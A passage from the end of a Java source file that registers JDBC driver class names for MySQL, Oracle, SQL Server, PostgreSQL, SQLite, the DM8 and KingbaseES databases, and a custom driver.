        mysqlDrives.add("com.mysql.cj.jdbc.Driver");
        oracleDrives.add("oracle.jdbc.driver.OracleDriver");
        oracleDrives.add("oracle.jdbc.OracleDriver");
        sqlserverDrives.add("com.microsoft.sqlserver.jdbc.SQLServerDriver");
        postgresqlDrives.add("org.postgresql.Driver");
        sqliteDrives.add("org.sqlite.JDBC");
        // 达梦 DM8（Oracle 兼容）/ 人大金仓 KingbaseES V8（PostgreSQL 兼容）
        dmDrives.add("dm.jdbc.driver.DmDriver");
        dmDrives.add("dm.jdbc.driver.DmdbDriver");
        kingbaseDrives.add("com.kingbase8.Driver");
        kingbaseDrives.add("com.kingbase.Driver");
        customDrives.add("my.sql.Driver");
    }
}
